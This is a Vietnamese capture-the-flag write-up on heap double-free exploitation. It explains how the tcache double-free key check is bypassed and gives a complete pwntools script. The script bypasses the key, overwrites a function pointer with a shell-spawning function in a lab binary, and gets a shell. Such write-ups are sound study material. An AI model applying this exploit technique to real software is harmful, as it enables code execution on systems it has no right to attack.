# Source

*Video anh Trí*: [[Heap] Bài 5: Double Free](https://youtu.be/OB8q0Fj91kU)

*nightmare*: [Double free](https://guyinatuxedo.github.io/27-edit_free_chunk/double_free_explanation/index.html)
# Double free

*Double free* xảy ra khi cùng 1 chunk được free 2 lần. Lúc này trong bins sẽ xuất hiện 2 bản sao của cùng 1 chunk và có thể được cấp phát 2 lần.

Điều này đồng nghĩa với việc 2 con trỏ cùng truy cập được chunk đó. Nếu 1 con trỏ dùng gọi hàm và 1 con trỏ có thể ghi đè dẫn đến việc bị tấn công.

*Lưu ý*: Trước khi free 1 chunk thì chương trình sẽ kiểm tra xem key có giống của chunk trước không. Nếu có thì chương trình sẽ ngưng thực thi.
Vậy nên người tấn công thường bypass bằng cách free 1 chunk nằm giữa 2 chunk giống nhau hoặc ghi đè key.

Ví dụ:

    *p1= malloc(0x10)
    *p2= malloc(0x20)
    
    free(p1)
    free(p2)
    free(p1)
    
    *p3= malloc(0x10)
    *p4= malloc(0x10)


<img width="980" height="663" alt="image" src="https://github.com/user-attachments/assets/380ff831-ee1a-4269-95d3-4108ade6f1e0" />

Lúc này cả *p3 và *p4 đều chứa địa chỉ của cùng 1 chunk.

# Phân tích challenge anh Trí

<img width="817" height="583" alt="image" src="https://github.com/user-attachments/assets/1e254fd4-93e7-43e1-a86b-47db2075bce0" />

Bài này cũng tương tự bài trước là [Use-After-Free](https://github.com/hongphatnguyen111991-coder/pwn/blob/main/Task4/User-After-Free.md) cũng chọn các hàm tương tác với `pet_list`.

Định dạng của `pet_list`:

<img width="516" height="127" alt="image" src="https://github.com/user-attachments/assets/b70d4d4e-7fae-4527-b746-9496bc2d546f" />

### 1. `add_pet(v6)`
<img width="630" height="205" alt="image" src="https://github.com/user-attachments/assets/4aa778a2-6d58-45e4-8d61-4f602876145c" />

Người dùng nhập name và age trong `pet_list`.
<br>

### 2. `change_type(v6)`
<img width="822" height="528" alt="image" src="https://github.com/user-attachments/assets/991d9525-bb4c-4c8e-93af-f1dfcadaa57f" />

Người dùng chọn dog_sound(), cat_sound(), duck_sound() để đưa vào trong `pet_list->sound`.
<br>

### 3. `remove_pet(v6)`
<img width="638" height="142" alt="image" src="https://github.com/user-attachments/assets/38b7095d-0070-4cbf-aa84-e00f20670bdd" />

Free chunk được `pet_list` trỏ đến. Tuy nhiên vì không có bước xóa con trỏ `pet_list` nên có lỗ hổng *Use-After-Free*.
<br>

### 4. `play_sound(v6)`
<img width="612" height="146" alt="image" src="https://github.com/user-attachments/assets/c16c32c9-c41a-4ea6-b2ec-226a75fecbfa" />

Thực thi hàm ở trong `pet_list->sound`.
<br>

### 5.   

<img width="577" height="322" alt="image" src="https://github.com/user-attachments/assets/f5b2472b-2881-45d1-9ff2-d482a157d6a6" />

Tại hàm main nếu chọn lựa chọn số 5 thì chương trình sẽ tạo 1 con trỏ đến chunk kích thước 0x68. Và vì 0x60 và 0x68 đều được tính chunk size thành 0x70 nên ta hoàn toàn có thể dùng con trỏ này để ghi đè lên các chunk `pet_list` đã được free.

### Mục tiêu khai thác
<img width="635" height="137" alt="image" src="https://github.com/user-attachments/assets/34a37813-52ea-43f1-b9b2-548f8cd5fad2" />

Hàm `human_sound()` gọi system('/bin/sh').

## Khai thác

Ý tưởng là dùng *Double free* để tạo ra 2 con trỏ cùng chứa 1 địa chỉ chunk. Dùng con trỏ feedback ghi đè `human_sound` lên `pet_list->sound`. Sau đó, con trỏ `pet_list[1]` gọi hàm `play_sound`.

-Thực hiện Double free:

      p.sendlineafter(b'>',b'1')      //add_pet(v6)
      p.sendlineafter(b'Index:',b'0')
      p.sendlineafter(b'>',b'2')
      p.sendlineafter(b'Name:',b'nyan')
      p.sendlineafter(b'Age:',b'1')

      p.sendlineafter(b'>',b'3')         //free lần 1
      p.sendlineafter(b'Index:',b'0')

<img width="660" height="187" alt="image" src="https://github.com/user-attachments/assets/9832312a-57a9-47e4-9aa2-6844b4787311" />

Lúc này sau khi free lần 1 thì có thể thấy trong chunk đã ghi 1 key vào để kiểm tra Double free. Key này lại nằm ngày vị trí của `pet_list->sound` mà chúng ta có thể thay đổi bằng `change_type(v6)`. 

<br>

Gọi hàm đổi key:

      p.sendlineafter(b'>',b'2')         //đổi key
      p.sendlineafter(b'Index:',b'0')
      p.sendlineafter(b'>',b'2')

<img width="813" height="187" alt="image" src="https://github.com/user-attachments/assets/f9d98af9-52b6-43a9-acbe-bedbb26cf29a" />

Lúc này key bị đổi thành địa chỉ hàm `cat_sound()` và có thể free lần 2.

Duplicate con trỏ và ghi đè:

      p.sendlineafter(b'>',b'3')         //free lần 2
      p.sendlineafter(b'Index:',b'0')

      //tạo con trỏ thứ 1 gọi play_sound
      p.sendlineafter(b'>',b'1')        
      p.sendlineafter(b'Index:',b'1')
      p.sendlineafter(b'>',b'2')
      p.sendlineafter(b'Name:',b'nyan')
      p.sendlineafter(b'Age:',b'1')

      //tạo con trỏ thứ 2 để ghi đè 
      payload=b'A'*8
      payload+=p64(exe.sym['human_sound'])
      p.sendlineafter(b'>',b'5')
      p.sendlineafter(b'Index:',b'0')
      p.sendlineafter(b'Your feedback:',payload)
      p.sendlineafter(b'(y/n):',b'n')

      //gọi play_sound
      p.sendlineafter(b'>',b'4')
      p.sendlineafter(b'Index:',b'0')

## Script python

      #!/usr/bin/env python3
      from pwn import *
      exe = ELF("./doublefree_patched",checksec=False)
      libc = ELF("./libc-2.31.so",checksec=False)
      ld = ELF("./ld-2.31.so",checksec=False)
      context.binary = exe
      p=process(exe.path)
      
      p.sendlineafter(b'>',b'1')
      p.sendlineafter(b'Index:',b'0')
      p.sendlineafter(b'>',b'2')
      p.sendlineafter(b'Name:',b'nyan')
      p.sendlineafter(b'Age:',b'1')
      
      
      p.sendlineafter(b'>',b'3')
      p.sendlineafter(b'Index:',b'0')
      
      p.sendlineafter(b'>',b'2')
      p.sendlineafter(b'Index:',b'0')
      p.sendlineafter(b'>',b'2')
      
      p.sendlineafter(b'>',b'3')
      p.sendlineafter(b'Index:',b'0')
      
      p.sendlineafter(b'>',b'1')
      p.sendlineafter(b'Index:',b'1')
      p.sendlineafter(b'>',b'2')
      p.sendlineafter(b'Name:',b'nyan')
      p.sendlineafter(b'Age:',b'1')
      
      payload=b'A'*8
      payload+=p64(exe.sym['human_sound'])
      p.sendlineafter(b'>',b'5')
      p.sendlineafter(b'Index:',b'0')
      p.sendlineafter(b'Your feedback:',payload)
      p.sendlineafter(b'(y/n):',b'n')
      
      p.sendlineafter(b'>',b'4')
      p.sendlineafter(b'Index:',b'0')
      
      p.interactive()
